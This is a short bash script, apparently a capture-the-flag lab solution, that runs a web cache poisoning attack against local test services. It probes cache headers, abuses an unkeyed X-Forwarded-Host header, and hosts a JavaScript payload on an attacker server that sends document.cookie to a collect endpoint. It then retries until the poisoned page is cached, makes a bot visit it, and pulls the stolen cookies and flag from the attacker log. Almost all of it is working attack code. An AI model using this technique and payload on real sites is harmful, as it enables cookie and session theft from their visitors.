#!/usr/bin/env bash
# 33 Web cache poisoning from a Kali terminal: watch X-Cache with curl -I, find the unkeyed reflected header,
# host the script at the path the page appends, re-send until a MISS stores our version.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000; A=http://localhost:5001; U="$T/cache/home?lang=en"
curl -s -X POST $A/reset >/dev/null; curl -s -X POST $T/cache/clear >/dev/null
for i in 1 2; do curl -s -D - -o /dev/null "$U" | grep -i '^x-cache'; done
curl -s -H 'X-Forwarded-Host: zq1.example' "$T/cache/home?cb=probe1" | grep -o '<script[^>]*>' | head -1
curl -s -X POST --data-binary "fetch('$A/collect?c='+encodeURIComponent(document.cookie))" $A/page/static/analytics.js | jq -c .
for i in $(seq 1 30); do
  c=$(curl -s -D /tmp/wk/w33.h -o /tmp/wk/w33.b -H 'X-Forwarded-Host: localhost:5001/page' "$U"; grep -i '^x-cache' /tmp/wk/w33.h | tr -d '\r' | awk '{print $2}')
  [ "$c" = MISS ] && { echo "[*] attempt $i: MISS -> poisoned"; break; }; sleep 1
done
grep -o '<script[^>]*>' /tmp/wk/w33.b | head -1
curl -s -G $T/bot/visit --data-urlencode demo=33 --data-urlencode "url=$U" | jq -c .
sleep 1; curl -s $A/log | jq -c '.[] | .args' | tee /tmp/wk/w33
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w33 | head -1)"
